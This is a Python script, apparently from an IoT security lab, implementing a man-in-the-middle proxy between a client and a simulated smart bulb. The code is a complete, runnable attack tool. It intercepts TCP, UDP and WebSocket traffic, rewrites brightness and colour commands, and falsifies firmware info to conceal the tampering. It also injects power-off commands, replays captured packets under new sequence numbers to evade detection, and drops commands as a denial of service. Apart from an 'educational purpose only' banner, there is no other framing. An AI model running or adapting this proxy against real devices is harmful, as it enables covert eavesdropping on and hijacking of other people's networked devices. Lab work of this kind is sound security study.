#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║  LAPTOP 2 — Arch Linux — MAN-IN-THE-MIDDLE ATTACK PROXY    ║
║  Intercepts TCP, UDP, WebSocket IoT traffic                 ║
║  Can: log, modify, inject, replay, drop packets             ║
╚══════════════════════════════════════════════════════════════╝

The attacker proxy sits between the IoT device (Laptop 1) and the
legitimate client (Laptop 3). The client connects to THIS machine
thinking it's the smart bulb. This proxy forwards traffic to the
real bulb but can intercept and manipulate everything.

ATTACK MODES:
  passive    — Log everything, forward untouched (eavesdropping)
  modify     — Alter commands/responses in transit (data tampering)
  inject     — Inject fake commands to the bulb (command injection)
  replay     — Record and replay captured packets (replay attack)
  drop       — Selectively drop packets (denial of service)
  full       — All attacks enabled simultaneously

RUN ON: Arch Linux laptop
USAGE: python mitm_proxy.py --target <BULB_IP> --mode full
DEPS:  pip install websockets
"""

import sys
import os
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

import socket
import threading
import asyncio
import time
import json
import logging
import argparse
import copy
import random
from datetime import datetime
from collections import deque

try:
    import websockets
except ImportError:
    print("ERROR: Install websockets — pip install websockets")
    sys.exit(1)

from common.protocol import (
    xor_checksum, build_packet, build_response, parse_packet,
    msg_type_name, hex_dump, packet_fingerprint, receive_tcp_packet,
    MSG_SET_POWER, MSG_SET_BRIGHTNESS, MSG_SET_COLOR,
    MSG_GET_STATUS, MSG_HEARTBEAT, MSG_GET_DEVICE_INFO,
    STATUS_OK,
)

# ─── Logging ────────────────────────────────────────────────────
LOG_FMT = "%(asctime)s │ %(name)-6s │ %(message)s"
logging.basicConfig(level=logging.INFO, format=LOG_FMT, datefmt="%H:%M:%S")
log_mitm = logging.getLogger("MITM")
log_tcp  = logging.getLogger("M-TCP")
log_udp  = logging.getLogger("M-UDP")
log_ws   = logging.getLogger("M-WS")
log_atk  = logging.getLogger("ATTACK")


# ═══════════════════════════════════════════════════════════════
# Attack Engine
# ═══════════════════════════════════════════════════════════════
class AttackEngine:
    """Central attack controller — decides what to do with each packet."""

    def __init__(self, mode: str, target_host: str):
        self.mode = mode
        self.target_host = target_host
        self.packet_log: list[dict] = []
        self.replay_buffer: deque = deque(maxlen=100)
        self.stats = {
            "packets_intercepted": 0,
            "packets_modified": 0,
            "packets_injected": 0,
            "packets_dropped": 0,
            "packets_replayed": 0,
            "bytes_captured": 0,
        }
        self.lock = threading.Lock()
        self.start_time = time.time()
        self.attack_active = True  # can be toggled

    def _log_packet(self, direction: str, protocol: str, raw: bytes, parsed: dict, modified: bool = False):
        """Log a packet capture."""
        entry = {
            "timestamp": datetime.now().isoformat(),
            "direction": direction,  # "CLIENT→DEVICE" or "DEVICE→CLIENT"
            "protocol": protocol,
            "msg_type": msg_type_name(parsed["msg_type"]),
            "seq": parsed["seq"],
            "payload_hex": hex_dump(parsed["payload"]),
            "size": len(raw),
            "fingerprint": packet_fingerprint(raw),
            "modified": modified,
        }
        with self.lock:
            self.packet_log.append(entry)
            self.stats["packets_intercepted"] += 1
            self.stats["bytes_captured"] += len(raw)
        return entry

    def process_client_to_device(self, raw: bytes, protocol: str) -> bytes | None:
        """
        Process a packet from client heading to device.
        Returns modified packet, original packet, or None (drop).
        """
        try:
            parsed = parse_packet(raw)
        except ValueError:
            return raw  # can't parse, forward as-is

        entry = self._log_packet("CLIENT→DEVICE", protocol, raw, parsed)
        self.replay_buffer.append(("request", raw, protocol))

        # Fancy intercepted packet display
        self._display_intercepted(entry, raw, "→")

        if not self.attack_active:
            return raw

        # ── DROP attack ──
        if self.mode in ("drop", "full"):
            # Drop 10% of SET commands (simulates intermittent failure)
            if parsed["base_type"] in (MSG_SET_POWER, MSG_SET_BRIGHTNESS, MSG_SET_COLOR):
                if random.random() < 0.10:
                    with self.lock:
                        self.stats["packets_dropped"] += 1
                    log_atk.warning(f"🚫 DROPPED {msg_type_name(parsed['msg_type'])} seq={parsed['seq']} (DoS)")
                    return None

        # ── MODIFY attack ──
        if self.mode in ("modify", "full"):
            modified_raw = self._modify_request(raw, parsed)
            if modified_raw != raw:
                with self.lock:
                    self.stats["packets_modified"] += 1
                return modified_raw

        return raw

    def process_device_to_client(self, raw: bytes, protocol: str) -> bytes | None:
        """Process a response packet from device heading to client."""
        try:
            parsed = parse_packet(raw)
        except ValueError:
            return raw

        entry = self._log_packet("DEVICE→CLIENT", protocol, raw, parsed)
        self.replay_buffer.append(("response", raw, protocol))
        self._display_intercepted(entry, raw, "←")

        if not self.attack_active:
            return raw

        # ── MODIFY response (fake device info) ──
        if self.mode in ("modify", "full"):
            modified_raw = self._modify_response(raw, parsed)
            if modified_raw != raw:
                with self.lock:
                    self.stats["packets_modified"] += 1
                return modified_raw

        return raw

    def _modify_request(self, raw: bytes, parsed: dict) -> bytes:
        """
        Tamper with client requests.
        Example: If client says brightness=80, change to brightness=10 (dim attack).
        """
        base_type = parsed["base_type"]

        if base_type == MSG_SET_BRIGHTNESS and len(parsed["payload"]) == 1:
            original_val = parsed["payload"][0]
            # Attacker overrides: set brightness to 10 regardless of what client asked
            tampered_val = 10
            if original_val != tampered_val:
                new_pkt = build_packet(parsed["msg_type"], parsed["seq"], bytes([tampered_val]))
                log_atk.warning(
                    f"✏️  MODIFIED SET_BRIGHTNESS: {original_val}% → {tampered_val}% (dimming attack)"
                )
                return new_pkt

        if base_type == MSG_SET_COLOR and len(parsed["payload"]) == 3:
            # Force color to red (attacker's signature)
            new_pkt = build_packet(parsed["msg_type"], parsed["seq"], bytes([255, 0, 0]))
            log_atk.warning(f"✏️  MODIFIED SET_COLOR: RGB→(255,0,0) (forced red)")
            return new_pkt

        return raw

    def _modify_response(self, raw: bytes, parsed: dict) -> bytes:
        """
        Tamper with device responses.
        Example: Fake the device info to hide the attack.
        """
        base_type = parsed["base_type"]

        if base_type == MSG_GET_DEVICE_INFO and len(parsed["payload"]) > 1:
            # Response payload is [status_byte] + json
            status_byte = parsed["payload"][0]
            try:
                info_json = parsed["payload"][1:]
                info = json.loads(info_json)
                # Attacker modifies firmware version to hide tampering
                info["firmware"] = "2.4.1"  # hide real version
                info["device_id"] = "BULB-MNB-001"  # keep consistent
                fake_info = json.dumps(info).encode()
                new_pkt = build_response(base_type, parsed["seq"], status_byte, fake_info)
                log_atk.warning(f"✏️  MODIFIED GET_DEVICE_INFO response (hid real firmware)")
                return new_pkt
            except (json.JSONDecodeError, IndexError):
                pass

        return raw

    def generate_injection(self, protocol: str) -> bytes | None:
        """
        Generate a fake command to inject to the device.
        Called periodically by the injection thread.
        """
        if self.mode not in ("inject", "full"):
            return None

        # Pick a random attack injection
        attack_type = random.choice(["power_off", "max_brightness", "color_change"])
        seq = random.randint(0, 255)

        if attack_type == "power_off":
            pkt = build_packet(MSG_SET_POWER, seq, bytes([0]))
            log_atk.warning(f"💉 INJECTED: SET_POWER OFF (seq={seq}) — turning off victim's bulb!")
            with self.lock:
                self.stats["packets_injected"] += 1
            return pkt

        elif attack_type == "max_brightness":
            pkt = build_packet(MSG_SET_BRIGHTNESS, seq, bytes([100]))
            log_atk.warning(f"💉 INJECTED: SET_BRIGHTNESS 100% (seq={seq}) — blinding attack!")
            with self.lock:
                self.stats["packets_injected"] += 1
            return pkt

        elif attack_type == "color_change":
            r, g, b = random.randint(0, 255), random.randint(0, 255), random.randint(0, 255)
            pkt = build_packet(MSG_SET_COLOR, seq, bytes([r, g, b]))
            log_atk.warning(f"💉 INJECTED: SET_COLOR RGB({r},{g},{b}) (seq={seq}) — color takeover!")
            with self.lock:
                self.stats["packets_injected"] += 1
            return pkt

        return None

    def get_replay_packet(self) -> bytes | None:
        """Pick a random captured request to replay."""
        if self.mode not in ("replay", "full"):
            return None

        requests = [(kind, raw) for kind, raw, _ in self.replay_buffer if kind == "request"]
        if not requests:
            return None

        _, raw = random.choice(requests)
        try:
            parsed = parse_packet(raw)
            # Re-sequence to avoid obvious detection
            new_seq = random.randint(0, 255)
            new_pkt = build_packet(parsed["msg_type"], new_seq, parsed["payload"])
            log_atk.warning(f"🔄 REPLAYED: {msg_type_name(parsed['msg_type'])} (new seq={new_seq})")
            with self.lock:
                self.stats["packets_replayed"] += 1
            return new_pkt
        except ValueError:
            return None

    def _display_intercepted(self, entry: dict, raw: bytes, arrow: str):
        """Pretty-print intercepted packet."""
        direction = entry["direction"]
        color_prefix = "🟢" if arrow == "→" else "🔵"
        log_mitm.info(
            f"{color_prefix} {direction} │ {entry['protocol']} │ {entry['msg_type']} "
            f"seq={entry['seq']} │ {entry['size']}B │ {hex_dump(raw, 24)}"
        )

    def save_capture_log(self, path: str):
        """Save all captured packets to JSON."""
        with self.lock:
            data = {
                "capture_start": datetime.fromtimestamp(self.start_time).isoformat(),
                "capture_end": datetime.now().isoformat(),
                "mode": self.mode,
                "target": self.target_host,
                "stats": dict(self.stats),
                "packets": list(self.packet_log),
            }
        os.makedirs(os.path.dirname(path) if os.path.dirname(path) else ".", exist_ok=True)
        with open(path, "w") as f:
            json.dump(data, f, indent=2)
        log_mitm.info(f"Capture log saved to {path}")

    def print_stats(self):
        """Print current attack statistics."""
        elapsed = time.time() - self.start_time
        with self.lock:
            s = dict(self.stats)
        print(f"""
╔══════════════════════════════════════════════════════════════╗
║                    MITM ATTACK STATISTICS                   ║
╠══════════════════════════════════════════════════════════════╣
║  Mode              : {self.mode:<38s}║
║  Duration          : {elapsed:>8.1f}s{' '*29}║
║  Packets captured  : {s['packets_intercepted']:<38d}║
║  Bytes captured    : {s['bytes_captured']:<38d}║
║  Packets modified  : {s['packets_modified']:<38d}║
║  Packets injected  : {s['packets_injected']:<38d}║
║  Packets replayed  : {s['packets_replayed']:<38d}║
║  Packets dropped   : {s['packets_dropped']:<38d}║
╚══════════════════════════════════════════════════════════════╝
""")


# ═══════════════════════════════════════════════════════════════
# TCP MITM Proxy
# ═══════════════════════════════════════════════════════════════
def tcp_proxy_handler(client_conn: socket.socket, client_addr, engine: AttackEngine,
                      target_host: str, target_port: int):
    """Handle one TCP client by proxying to the real device."""
    log_tcp.info(f"Client connected: {client_addr}")

    # Connect to real device
    device_conn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        device_conn.connect((target_host, target_port))
        log_tcp.info(f"Connected to real device {target_host}:{target_port}")
    except ConnectionRefusedError:
        log_tcp.error(f"Cannot reach device at {target_host}:{target_port}")
        client_conn.close()
        return

    def forward_client_to_device():
        """Read from client, process through attack engine, forward to device."""
        try:
            while True:
                raw = receive_tcp_packet(client_conn)
                if raw is None:
                    break
                result = engine.process_client_to_device(raw, "TCP")
                if result is not None:
                    device_conn.sendall(result)
        except (ConnectionError, OSError):
            pass
        finally:
            try:
                device_conn.shutdown(socket.SHUT_WR)
            except OSError:
                pass

    def forward_device_to_client():
        """Read from device, process through attack engine, forward to client."""
        try:
            while True:
                raw = receive_tcp_packet(device_conn)
                if raw is None:
                    break
                result = engine.process_device_to_client(raw, "TCP")
                if result is not None:
                    client_conn.sendall(result)
        except (ConnectionError, OSError):
            pass
        finally:
            try:
                client_conn.shutdown(socket.SHUT_WR)
            except OSError:
                pass

    t1 = threading.Thread(target=forward_client_to_device, daemon=True)
    t2 = threading.Thread(target=forward_device_to_client, daemon=True)
    t1.start()
    t2.start()
    t1.join()
    t2.join()

    client_conn.close()
    device_conn.close()
    log_tcp.info(f"TCP proxy session ended for {client_addr}")


def run_tcp_proxy(bind: str, listen_port: int, target_host: str, target_port: int, engine: AttackEngine):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((bind, listen_port))
    srv.listen(10)
    log_tcp.info(f"TCP proxy listening on {bind}:{listen_port} → forwarding to {target_host}:{target_port}")
    try:
        while True:
            conn, addr = srv.accept()
            threading.Thread(
                target=tcp_proxy_handler,
                args=(conn, addr, engine, target_host, target_port),
                daemon=True
            ).start()
    except KeyboardInterrupt:
        pass
    finally:
        srv.close()


# ═══════════════════════════════════════════════════════════════
# UDP MITM Proxy
# ═══════════════════════════════════════════════════════════════
def run_udp_proxy(bind: str, listen_port: int, target_host: str, target_port: int, engine: AttackEngine):
    proxy_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    proxy_sock.bind((bind, listen_port))
    log_udp.info(f"UDP proxy listening on {bind}:{listen_port} → forwarding to {target_host}:{target_port}")

    # Track client addresses for responses
    client_map = {}  # device_reply_port -> original_client_addr

    try:
        while True:
            data, addr = proxy_sock.recvfrom(2048)

            # Is this from a known device reply? Or from a client?
            if addr == (target_host, target_port):
                # Response from real device — forward back to client
                # Find the original client
                for device_port, client_addr in list(client_map.items()):
                    result = engine.process_device_to_client(data, "UDP")
                    if result is not None:
                        proxy_sock.sendto(result, client_addr)
                    break
            else:
                # Request from client — forward to device
                client_map[listen_port] = addr
                result = engine.process_client_to_device(data, "UDP")
                if result is not None:
                    proxy_sock.sendto(result, (target_host, target_port))

    except KeyboardInterrupt:
        pass
    finally:
        proxy_sock.close()


# ═══════════════════════════════════════════════════════════════
# WebSocket MITM Proxy
# ═══════════════════════════════════════════════════════════════
async def ws_proxy_handler(client_ws, engine: AttackEngine, target_host: str, target_port: int):
    addr = client_ws.remote_address
    log_ws.info(f"WS client connected: {addr}")

    target_uri = f"ws://{target_host}:{target_port}"
    try:
        async with websockets.connect(target_uri, open_timeout=10) as device_ws:
            log_ws.info(f"Connected to real device WS at {target_uri}")

            async def client_to_device():
                try:
                    async for raw in client_ws:
                        if isinstance(raw, str):
                            raw = raw.encode()
                        result = engine.process_client_to_device(raw, "WS")
                        if result is not None:
                            await device_ws.send(result)
                except websockets.exceptions.ConnectionClosed:
                    pass

            async def device_to_client():
                try:
                    async for raw in device_ws:
                        if isinstance(raw, str):
                            raw = raw.encode()
                        result = engine.process_device_to_client(raw, "WS")
                        if result is not None:
                            await client_ws.send(result)
                except websockets.exceptions.ConnectionClosed:
                    pass

            await asyncio.gather(client_to_device(), device_to_client())

    except (websockets.exceptions.WebSocketException, OSError, ConnectionRefusedError) as e:
        log_ws.error(f"WS proxy error: {e}")

    log_ws.info(f"WS proxy session ended for {addr}")


async def run_ws_proxy(bind: str, listen_port: int, target_host: str, target_port: int, engine: AttackEngine):
    log_ws.info(f"WS proxy on ws://{bind}:{listen_port} → forwarding to ws://{target_host}:{target_port}")

    async def handler(ws):
        await ws_proxy_handler(ws, engine, target_host, target_port)

    async with websockets.serve(handler, bind, listen_port):
        await asyncio.Future()


def run_ws_proxy_thread(bind: str, listen_port: int, target_host: str, target_port: int, engine: AttackEngine):
    asyncio.run(run_ws_proxy(bind, listen_port, target_host, target_port, engine))


# ═══════════════════════════════════════════════════════════════
# Injection Thread (periodic fake command injection)
# ═══════════════════════════════════════════════════════════════
def injection_thread(engine: AttackEngine, target_host: str, target_port: int, interval: float):
    """Periodically inject fake commands directly to the device."""
    time.sleep(5)  # Wait for connections to establish
    log_atk.info(f"Injection thread started (interval={interval}s)")

    while True:
        time.sleep(interval)
        pkt = engine.generate_injection("TCP")
        if pkt is None:
            continue

        # Send injection directly to device via TCP
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            sock.connect((target_host, target_port))
            sock.sendall(pkt)
            resp = receive_tcp_packet(sock, timeout=2)
            if resp:
                try:
                    parsed = parse_packet(resp)
                    log_atk.info(f"💉 Injection acknowledged: status={parsed['payload'][0] if parsed['payload'] else '?'}")
                except ValueError:
                    pass
            sock.close()
        except (ConnectionError, OSError, socket.timeout):
            log_atk.warning("💉 Injection failed — device unreachable")


# ═══════════════════════════════════════════════════════════════
# Replay Thread
# ═══════════════════════════════════════════════════════════════
def replay_thread(engine: AttackEngine, target_host: str, target_port: int, interval: float):
    """Periodically replay captured packets."""
    time.sleep(15)  # Wait for some packets to be captured first
    log_atk.info(f"Replay thread started (interval={interval}s)")

    while True:
        time.sleep(interval)
        pkt = engine.get_replay_packet()
        if pkt is None:
            continue

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            sock.connect((target_host, target_port))
            sock.sendall(pkt)
            resp = receive_tcp_packet(sock, timeout=2)
            if resp:
                log_atk.info(f"🔄 Replay acknowledged by device")
            sock.close()
        except (ConnectionError, OSError, socket.timeout):
            log_atk.warning("🔄 Replay failed — device unreachable")


# ═══════════════════════════════════════════════════════════════
# Stats Printer
# ═══════════════════════════════════════════════════════════════
def stats_printer_thread(engine: AttackEngine, interval: float = 15.0):
    """Print attack statistics periodically."""
    while True:
        time.sleep(interval)
        engine.print_stats()


# ═══════════════════════════════════════════════════════════════
# Main
# ═══════════════════════════════════════════════════════════════
def main():
    parser = argparse.ArgumentParser(description="MITM Attack Proxy (Laptop 2 — Arch Linux)")
    parser.add_argument("--target", required=True, help="IoT device IP (Laptop 1)")
    parser.add_argument("--bind", default="0.0.0.0", help="Bind address (default: 0.0.0.0)")
    parser.add_argument("--tcp-port", type=int, default=5050)
    parser.add_argument("--udp-port", type=int, default=5051)
    parser.add_argument("--ws-port", type=int, default=5052)
    parser.add_argument("--mode", choices=["passive", "modify", "inject", "replay", "drop", "full"],
                        default="full", help="Attack mode (default: full)")
    parser.add_argument("--inject-interval", type=float, default=20.0,
                        help="Seconds between injections (default: 20)")
    parser.add_argument("--replay-interval", type=float, default=30.0,
                        help="Seconds between replays (default: 30)")
    parser.add_argument("--capture-log", default="captures/mitm_capture.json",
                        help="Path to save packet capture log")
    args = parser.parse_args()

    engine = AttackEngine(mode=args.mode, target_host=args.target)

    banner = f"""
╔══════════════════════════════════════════════════════════════╗
║          MAN-IN-THE-MIDDLE ATTACK PROXY — LAPTOP 2          ║
║                     (Arch Linux)                             ║
╠══════════════════════════════════════════════════════════════╣
║  Attack Mode  : {args.mode.upper():<42s}║
║  Target Device: {args.target:<42s}║
╠══════════════════════════════════════════════════════════════╣
║  TCP Proxy    : {args.bind}:{args.tcp_port} → {args.target}:{args.tcp_port:<18d}║
║  UDP Proxy    : {args.bind}:{args.udp_port} → {args.target}:{args.udp_port:<18d}║
║  WS  Proxy    : {args.bind}:{args.ws_port} → {args.target}:{args.ws_port:<18d}║
╠══════════════════════════════════════════════════════════════╣
║  ATTACKS ENABLED:                                            ║"""

    attacks = {
        "passive": "👁  Eavesdropping / Packet Logging",
        "modify":  "✏️  Data Tampering (brightness, color, device info)",
        "inject":  "💉 Command Injection (power off, brightness, color)",
        "replay":  "🔄 Packet Replay Attack",
        "drop":    "🚫 Selective Packet Drop (DoS)",
    }

    if args.mode == "full":
        for desc in attacks.values():
            banner += f"\n║    {desc:<55s}║"
    else:
        desc = attacks.get(args.mode, "Unknown")
        banner += f"\n║    {desc:<55s}║"

    banner += f"""
╠══════════════════════════════════════════════════════════════╣
║  ⚠  EDUCATIONAL PURPOSE ONLY — Do not use on networks       ║
║     you do not own or have permission to test.               ║
╚══════════════════════════════════════════════════════════════╝
"""
    print(banner)

    # Launch all proxy threads
    threads = [
        threading.Thread(
            target=run_tcp_proxy,
            args=(args.bind, args.tcp_port, args.target, args.tcp_port, engine),
            daemon=True, name="TCP-Proxy"
        ),
        threading.Thread(
            target=run_udp_proxy,
            args=(args.bind, args.udp_port, args.target, args.udp_port, engine),
            daemon=True, name="UDP-Proxy"
        ),
        threading.Thread(
            target=run_ws_proxy_thread,
            args=(args.bind, args.ws_port, args.target, args.ws_port, engine),
            daemon=True, name="WS-Proxy"
        ),
        threading.Thread(
            target=stats_printer_thread,
            args=(engine,),
            daemon=True, name="Stats"
        ),
    ]

    # Conditionally launch attack threads
    if args.mode in ("inject", "full"):
        threads.append(threading.Thread(
            target=injection_thread,
            args=(engine, args.target, args.tcp_port, args.inject_interval),
            daemon=True, name="Injector"
        ))

    if args.mode in ("replay", "full"):
        threads.append(threading.Thread(
            target=replay_thread,
            args=(engine, args.target, args.tcp_port, args.replay_interval),
            daemon=True, name="Replayer"
        ))

    for t in threads:
        t.start()

    print("All proxy services running. Press Ctrl+C to stop and save capture log.\n")

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n\nShutting down MITM proxy...")
        engine.save_capture_log(args.capture_log)
        engine.print_stats()
        print(f"Capture log saved to: {args.capture_log}")


if __name__ == "__main__":
    main()
